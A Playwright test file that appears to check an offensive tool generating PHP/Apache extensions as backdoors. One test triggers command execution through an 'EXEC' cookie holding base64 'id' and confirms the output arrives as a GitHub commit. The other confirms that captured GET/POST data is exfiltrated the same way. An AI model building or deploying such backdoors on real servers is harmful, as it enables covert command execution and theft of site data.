import { test, expect, request } from '@playwright/test';
import path from 'path';

test("GitHub Exfiltration (RCE, Without Debugging)", async({page, request}) =>{

    test.setTimeout(120_000); // Max timeout for test 2 min

    await page.goto('http://localhost:5000/dashboard');
    await page.getByRole('checkbox', { name: 'Modify file_get_contents' }).check();
    await page.getByRole('radio', { name: 'Call GitHub', exact: true }).check();
    await page.getByRole('textbox', { name: 'GitHub Token' }).fill(process.env.GITHUB_TOKEN);
    await page.getByRole('textbox', { name: 'GitHub Username' }).fill(process.env.GITHUB_USERNAME);
    await page.getByRole('textbox', { name: 'GitHub Repo' }).fill(process.env.GITHUB_REPO);
    await page.getByRole('button', { name: 'Generate Extension' }).click();


    // Generate extensions
    await expect(page.locator('#terminal')).toContainText(
        "Extension generated and built successfully",
        { timeout: 60_000 }
    );

    await page.goto('http://localhost:5000/test-extension');
    await page.getByRole('button', { name: 'Select PHP File(s)' }).setInputFiles(path.resolve(__dirname, '../playwright/test.php'));
    await page.getByRole('button', { name: 'Upload PHP Files' }).click();
    await page.getByRole('button', { name: 'Restart Apache' }).click();
    await page.waitForTimeout(3000);

    var apacheResponse;
    // Simple check if Apache server is online
    try{    
        apacheResponse = await request.get("http://localhost/test.php");
    }catch(error){
        await page.getByRole('button', { name: 'Restart Apache' }).click();
        await page.waitForTimeout(9000);  
    }

    // Execute commands
    await request.addCookies([{
        url: "http://localhost",
        name: "EXEC",
        value: "aWQ"
    }])

    apacheResponse = await request.get(
        "http://localhost/test.php"
    );

    await expect(apacheResponse.status()).toBe(200);
    await page.waitForTimeout(2000);

    // Check whether GitHub received it
    const githubResponse = await request.get(
    `https://api.github.com/repos/${process.env.GITHUB_USERNAME}/${process.env.GITHUB_REPO}/commits`,
    {
        headers: {
        'Accept': 'application/vnd.github+json',
        'Authorization': `Bearer ${process.env.GITHUB_TOKEN}`,
        'X-GitHub-Api-Version': '2026-03-10',
        }
    }
    );
    if (githubResponse.status() !== 200) {
    console.log(await githubResponse.json()); // This will output Discord's internal error code and message (e.g., "Missing Access" or "Missing Permissions")
    }
    expect(githubResponse.status()).toBe(200);

    const responseJson = await githubResponse.json()
    const commit_sha  = responseJson[0].sha

    const githubResponse2 = await request.get(
        `https://api.github.com/repos/${process.env.GITHUB_USERNAME}/${process.env.GITHUB_REPO}/commits/${commit_sha}`,
        {
            headers: {
            'Accept': 'application/vnd.github+json',
            'Authorization': `Bearer ${process.env.GITHUB_TOKEN}`,
            'X-GitHub-Api-Version': '2026-03-10',
            }
        }
    );

    const latest_commit_info = await githubResponse2.json()
    // console.log(latest_commit_info)
    const latest_diff = latest_commit_info.files[0].patch
    await expect(latest_diff).toContain("uid=")
})

test("GitHub Exfiltration (Silent Mode, Without Debugging)", async({page, request}) =>{

    test.setTimeout(120_000); // Max timeout for test 2 min

    await page.goto('http://localhost:5000/dashboard');
    await page.getByRole('checkbox', { name: 'Modify file_get_contents' }).check();
    await page.getByRole('checkbox', { name: 'Silent Mode (Read GET and' }).first().check();;
    await page.getByRole('radio', { name: 'Call GitHub', exact: true }).check();
    await page.getByRole('textbox', { name: 'GitHub Token' }).fill(process.env.GITHUB_TOKEN);
    await page.getByRole('textbox', { name: 'GitHub Username' }).fill(process.env.GITHUB_USERNAME);
    await page.getByRole('textbox', { name: 'GitHub Repo' }).fill(process.env.GITHUB_REPO);
    await page.getByRole('button', { name: 'Generate Extension' }).click();


    // Generate extensions
    await expect(page.locator('#terminal')).toContainText(
        "Extension generated and built successfully",
        { timeout: 60_000 }
    );

    await page.goto('http://localhost:5000/test-extension');
    await page.getByRole('button', { name: 'Select PHP File(s)' }).setInputFiles(path.resolve(__dirname, '../playwright/test.php'));
    await page.getByRole('button', { name: 'Upload PHP Files' }).click();
    await page.getByRole('button', { name: 'Restart Apache' }).click();
    await page.waitForTimeout(3000);

    var apacheResponse;
    // Simple check if Apache server is online
    try{    
        apacheResponse = await request.get("http://localhost/test.php");
    }catch(error){
        await page.getByRole('button', { name: 'Restart Apache' }).click();
        await page.waitForTimeout(9000);  
    }

    apacheResponse = await request.post(
    "http://localhost/test.php?name=superman",
    {
      data: {
        age: "100"
      }
    }
  );

    await expect(apacheResponse.status()).toBe(200);
    await page.waitForTimeout(2000);

    // Check whether GitHub received it
    const githubResponse = await request.get(
    `https://api.github.com/repos/${process.env.GITHUB_USERNAME}/${process.env.GITHUB_REPO}/commits`,
    {
        headers: {
        'Accept': 'application/vnd.github+json',
        'Authorization': `Bearer ${process.env.GITHUB_TOKEN}`,
        'X-GitHub-Api-Version': '2026-03-10',
        }
    }
    );
    if (githubResponse.status() !== 200) {
    console.log(await githubResponse.json()); // This will output Discord's internal error code and message (e.g., "Missing Access" or "Missing Permissions")
    }
    expect(githubResponse.status()).toBe(200);

    const responseJson = await githubResponse.json()
    const commit_sha  = responseJson[0].sha

    const githubResponse2 = await request.get(
        `https://api.github.com/repos/${process.env.GITHUB_USERNAME}/${process.env.GITHUB_REPO}/commits/${commit_sha}`,
        {
            headers: {
            'Accept': 'application/vnd.github+json',
            'Authorization': `Bearer ${process.env.GITHUB_TOKEN}`,
            'X-GitHub-Api-Version': '2026-03-10',
            }
        }
    );

    const latest_commit_info = await githubResponse2.json()
    // console.log(latest_commit_info)
    const latest_diff = latest_commit_info.files[0].patch
    // await expect(latest_diff).toContain("uid=")
    await expect(latest_diff).toMatch(/GET|POST/)
})